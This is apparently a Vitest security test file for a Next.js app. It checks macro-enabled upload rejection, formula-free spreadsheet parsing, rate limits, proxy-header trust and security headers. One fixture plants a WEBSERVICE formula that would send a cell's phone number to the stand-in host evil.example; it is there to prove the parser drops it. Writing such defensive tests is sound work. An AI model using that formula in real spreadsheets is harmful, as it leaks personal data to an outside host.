import { readFileSync } from "node:fs";
import { join } from "node:path";
import * as XLSX from "xlsx";
import { describe, expect, test } from "vitest";
import nextConfig from "../../../next.config";
import { parseSheet } from "@/lib/ingest/parse";
import { hasMacros, validateUploads } from "@/lib/ingest/upload";
import {
  allow,
  blocked,
  enforce,
  hit,
  ipKey,
  keysOf,
  POLICIES,
  resetRateLimits,
} from "@/lib/rate-limit";

const zipHead = new Uint8Array([0x50, 0x4b, 0x03, 0x04]);

describe("uploads", () => {
  test("the demo workbooks have no macros", () => {
    for (const f of ["head_office_master.xlsx", "payroll_bank_details.xlsx"])
      expect(
        hasMacros(new Uint8Array(readFileSync(join("tests/fixtures/demo", f)))),
      ).toBe(false);
  });
  test("a macro-enabled workbook renamed to .xlsx is refused", () => {
    const fake = new TextEncoder().encode(
      "PK\u0003\u0004....xl/vbaProject.bin....",
    );
    expect(hasMacros(fake)).toBe(true);
    expect(
      validateUploads([
        { name: "pay.xlsx", size: fake.length, head: zipHead, bytes: fake },
      ]).map((i) => i.code),
    ).toEqual(["macro_enabled"]);
  });
  test(".xlsm and legacy Excel names get a specific message", () => {
    const [issue] = validateUploads([
      { name: "Salary Sheet.XLSM", size: 10, head: zipHead },
    ]);
    expect(issue).toMatchObject({ code: "macro_enabled" });
    expect(issue?.message).toContain("Save the sheet as .xlsx");
    expect(
      validateUploads([{ name: "old.xls", size: 10, head: zipHead }])[0]?.code,
    ).toBe("macro_enabled");
  });
  test("formulas are never read: only cached values, even external links", () => {
    const ws = XLSX.utils.aoa_to_sheet([
      ["Name", "Phone", "Email"],
      ["Asha Rao", "9000010001", "asha@example.com"],
    ]);
    ws["B2"] = {
      t: "s",
      v: "9000010001",
      f: 'WEBSERVICE("http://evil.example/x?"&A2)',
    };
    ws["C2"] = { t: "s", v: "asha@example.com", f: "[1]Sheet1!C2" };
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "Staff");
    const bytes = new Uint8Array(
      XLSX.write(wb, { type: "array", bookType: "xlsx" }) as ArrayBuffer,
    );
    const sheet = parseSheet(bytes, "staff.xlsx");
    const text = JSON.stringify(sheet);
    expect(text).toContain("9000010001");
    expect(text).not.toMatch(/WEBSERVICE|evil\.example|\[1\]Sheet1/);
  });
});

describe("rate limits", () => {
  test("policies match the hardening plan", () => {
    expect(POLICIES.action).toEqual({ limit: 10, windowMs: 60_000 });
    expect(POLICIES.reportAsk).toEqual({ limit: 20, windowMs: 600_000 });
    expect(POLICIES.login).toEqual({ limit: 10, windowMs: 600_000 });
    expect(POLICIES.importUpload).toEqual({ limit: 5, windowMs: 60_000 });
  });
  test("per IP and per user: either key running out blocks; windows reset", () => {
    resetRateLimits();
    const t = 5_000_000;
    for (let i = 0; i < 5; i++)
      expect(allow("importUpload", ["ip:1", `user:${i}`], t)).toBe(true);
    expect(allow("importUpload", ["ip:1", "user:new"], t)).toBe(false); // IP exhausted
    expect(allow("importUpload", ["ip:2", "user:new"], t)).toBe(true);
    expect(allow("importUpload", ["ip:1", "user:x"], t + 60_000)).toBe(true);
  });
  test("sign-in: only failures count, and blocked() does not use up the allowance", () => {
    resetRateLimits();
    const t = 9_000_000;
    for (let i = 0; i < 50; i++)
      expect(blocked("login", "ip:7", t)).toBe(false);
    for (let i = 0; i < 10; i++) hit("login", "ip:7", t);
    expect(blocked("login", "ip:7", t)).toBe(true);
    expect(blocked("login", "ip:7", t + 600_000)).toBe(false);
  });
  test("client-sent X-Forwarded-For is ignored unless a trusted proxy is configured", () => {
    const h = new Headers({
      "x-forwarded-for": "6.6.6.6, 10.0.0.1",
      "x-real-ip": "7.7.7.7",
    });
    expect(ipKey(h, false)).toBeNull();
    expect(ipKey(h, true)).toBe("ip:7.7.7.7");
    expect(
      ipKey(new Headers({ "x-forwarded-for": "6.6.6.6, 10.0.0.1" }), true),
    ).toBe("ip:6.6.6.6");
    expect(keysOf(null, "user:1")).toEqual(["user:1"]);
  });
  test("enforce throws 429 RATE_LIMITED", () => {
    resetRateLimits();
    for (let i = 0; i < 10; i++) enforce("action", ["ip:9"]);
    expect(() => enforce("action", ["ip:9"])).toThrow(
      expect.objectContaining({ status: 429, code: "RATE_LIMITED" }),
    );
  });
});

describe("security headers", () => {
  test("CSP and friends on every route; no-referrer on action links", async () => {
    const rules = await nextConfig.headers!();
    const all = rules.find((r) => r.source === "/:path*")!;
    const h = Object.fromEntries(all.headers.map((x) => [x.key, x.value]));
    expect(h["Content-Security-Policy"]).toContain("default-src 'self'");
    expect(h["Content-Security-Policy"]).toContain("frame-ancestors 'none'");
    expect(h["Content-Security-Policy"]).toContain(
      "img-src 'self' data: blob:",
    );
    expect(h["X-Content-Type-Options"]).toBe("nosniff");
    expect(h["Referrer-Policy"]).toBe("strict-origin-when-cross-origin");
    expect(h["Permissions-Policy"]).toBe(
      "camera=(), microphone=(), geolocation=()",
    );
    const action = rules.find((r) => r.source === "/a/:path*")!;
    expect(rules.indexOf(action)).toBeGreaterThan(rules.indexOf(all));
    expect(action.headers.find((x) => x.key === "Referrer-Policy")?.value).toBe(
      "no-referrer",
    );
  });
});
